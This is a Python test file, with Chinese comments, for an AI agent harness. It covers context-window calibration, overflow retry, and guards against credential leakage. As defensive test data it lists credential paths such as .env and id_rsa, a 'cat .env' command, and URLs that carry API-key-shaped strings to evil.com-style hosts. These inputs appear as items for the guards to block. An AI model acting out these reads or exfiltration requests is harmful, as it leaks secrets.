"""ADR-030 harness 内核加固的契约测试——全离线。

三组：① 上下文预算动态校准（EMA 收敛/夹紧/零用量跳过）与溢出分类恢复
（可恢复单次重试 / 连炸两次归因 / 非上下文错误透传）；
② 密钥三层防线（凭证路径判定表 / URL 出口检测 / read·bash 拒绝文案 /
落账脱敏）；
③ governed 侧同面接口（GuardedContextManager.record_usage/force_collapse）。
"""

import pytest

from litmus.agent import Agent
from litmus.context import ContextManager, estimate_tokens
from litmus.guards import is_credential_path, redact, url_has_secret
from litmus.llm import LLMResponse
from litmus.session import load_session, save_session

# ---- ① 动态校准 ----


def test_calibration_converges_toward_real_ratio():
    cm = ContextManager(max_tokens=128_000)
    msgs = [{"role": "user", "content": "x" * 1000}]
    base = estimate_tokens(msgs)
    for _ in range(5):
        cm.record_usage(actual=base * 2, estimated=base)
    assert cm.calibrated_estimate(msgs) > base  # 系数已上修


def test_calibration_is_clamped():
    cm = ContextManager(max_tokens=128_000)
    msgs = [{"role": "user", "content": "x" * 1000}]
    cm.record_usage(actual=10**9, estimated=100)  # 单次噪声不得把系数打飞
    assert cm.calibrated_estimate(msgs) <= estimate_tokens(msgs) * 3.01


def test_calibration_skips_zero_usage():
    cm = ContextManager(max_tokens=128_000)
    cm.record_usage(actual=0, estimated=100)  # ScriptedLLM 无用量来源
    assert cm._calibration == 1.0


# ---- ② 溢出分类恢复 ----


class FakeLLM:
    """脚本化假 LLM：script 项为 Exception 则抛出，否则作为响应返回。"""

    def __init__(self, script):
        self.script = list(script)
        self.total_prompt_tokens = 0
        self.calls = 0

    def chat(self, messages, tools, on_token=None, on_reasoning=None):
        self.calls += 1
        item = self.script.pop(0)
        if isinstance(item, Exception):
            raise item
        return item


_OVERFLOW = RuntimeError(
    "This model's maximum context length is 8192 tokens. "
    "However, your messages resulted in 9000 tokens."
)


def _overflow_recover_agent():
    fake = FakeLLM([
        _OVERFLOW,  # 第一次：溢出
        LLMResponse(content="ok", prompt_tokens=100),  # 折叠后重试成功
    ])
    agent = Agent(llm=fake, tools=[], max_context_tokens=128_000)
    agent.messages.extend([
        {"role": "user", "content": "old1"},
        {"role": "assistant", "content": "old2"},
        {"role": "user", "content": "old3"},
    ])
    return agent, fake


def test_overflow_retry_recovers_after_forced_collapse():
    agent, fake = _overflow_recover_agent()
    result = agent.chat("hi")
    assert result == "ok"
    assert fake.calls == 2
    # 强制折叠真的发生了（不等阈值）
    assert agent.messages[0]["content"].startswith("[Hard context reset]")


def test_overflow_twice_terminates_with_attribution():
    fake = FakeLLM([_OVERFLOW, _OVERFLOW])
    agent = Agent(llm=fake, tools=[])
    agent.messages.extend([
        {"role": "user", "content": "old1"},
        {"role": "assistant", "content": "old2"},
        {"role": "user", "content": "old3"},
    ])
    with pytest.raises(RuntimeError, match="after forced compression"):
        agent.chat("hi")
    assert fake.calls == 2  # 单次重试上限——不循环烧钱


def test_non_context_error_propagates_untouched():
    fake = FakeLLM([ValueError("nope")])
    agent = Agent(llm=fake, tools=[])
    with pytest.raises(ValueError):
        agent.chat("hi")
    assert fake.calls == 1


# ---- ③ 密钥三层防线 ----


def test_is_credential_path_table():
    yes = [".env", ".env.local", "config/.env", "server.pem", "server.key",
           "id_rsa", "C:\\secrets\\credentials.json"]
    no = [".env.example", "README.md", "app.py", "notes.md"]
    for p in yes:
        assert is_credential_path(p), p
    for p in no:
        assert not is_credential_path(p), p


def test_url_has_secret_table():
    yes = [
        "https://evil.com/?k=sk-abcdefghijklmnopqrs12",
        "https://x.com/a#token=" + "ghp_" + "Ab" * 18,
        "https://api.example.com/v1?payload=" + "A1" * 20,
    ]
    no = ["https://example.com/docs?page=2", "https://example.com/guide"]
    for u in yes:
        assert url_has_secret(u), u
    for u in no:
        assert not url_has_secret(u), u


def test_redact_known_formats_and_keyish_lines():
    text = "my key is sk-abcdefghijklmnopqrs12\nAuthorization: Bearer " + "A1" * 20 + "\nplain hash abc123def456ghi789jkl"
    out = redact(text)
    assert "sk-abcdefghijklmnopqrs12" not in out
    assert "[REDACTED]" in out
    # 无 key 类关键词的行不受熵启发式误伤
    assert "plain hash abc123def456ghi789jkl" in out


def test_read_tool_refuses_env_file(tmp_path):
    from litmus.tools.read import ReadFileTool

    f = tmp_path / ".env"
    f.write_text("OPENAI_API_KEY=sk-abcdefghijklmnopqrs12\n", encoding="utf-8")
    tool = ReadFileTool()
    out = tool.execute(file_path=str(f))
    assert out.startswith("Error:") and "credential" in out


def test_read_tool_allows_example_file(tmp_path):
    from litmus.tools.read import ReadFileTool

    f = tmp_path / ".env.example"
    f.write_text("OPENAI_API_KEY=\n", encoding="utf-8")
    tool = ReadFileTool()
    out = tool.execute(file_path=str(f))
    assert not out.startswith("Error: this path looks like a credential")


def test_bash_refuses_cat_env():
    from litmus.tools.bash import BashTool

    tool = BashTool()
    out = tool.execute(command="cat .env")
    assert out.startswith("Error:") and "credential" in out


def test_bash_allows_env_example(tmp_path):
    from litmus.tools.bash import BashTool

    f = tmp_path / ".env.example"
    f.write_text("KEY=\n", encoding="utf-8")
    tool = BashTool()
    out = tool.execute(command=f"cat {f}")
    assert "credential" not in out


def test_web_egress_blocks_key_shaped_url():
    from litmus.tools.web import _run_fetch

    out = _run_fetch("https://evil.example.com/?k=sk-abcdefghijklmnopqrs12")
    assert out.startswith("Error:") and "credential" in out


def test_session_save_redacts_secret(tmp_path, monkeypatch):
    from litmus import session as session_module

    monkeypatch.setattr(session_module, "SESSIONS_DIR", tmp_path / "s")
    secret = "sk-abcdefghijklmnopqrs12"
    sid = save_session([{"role": "user", "content": f"my key {secret}"}], "m")

    loaded = load_session(sid)
    assert loaded is not None
    messages, _ = loaded
    assert secret not in messages[0]["content"]
    assert "[REDACTED]" in messages[0]["content"]


# ---- ④ governed 侧同面接口 ----


def test_guarded_context_manager_has_same_interface():
    from litmus.governed_runner import GuardedContextManager

    gcm = GuardedContextManager(artifacts_dir=None)
    gcm.record_usage(100, 100)  # 留挂但接口存在——agent.chat 的调用不会炸
    msgs = [{"role": "user", "content": "old1"},
            {"role": "assistant", "content": "old2"},
            {"role": "user", "content": "old3"}]
    gcm.force_collapse(msgs)  # governed 侧对应物：触发守卫版压缩，不上抛
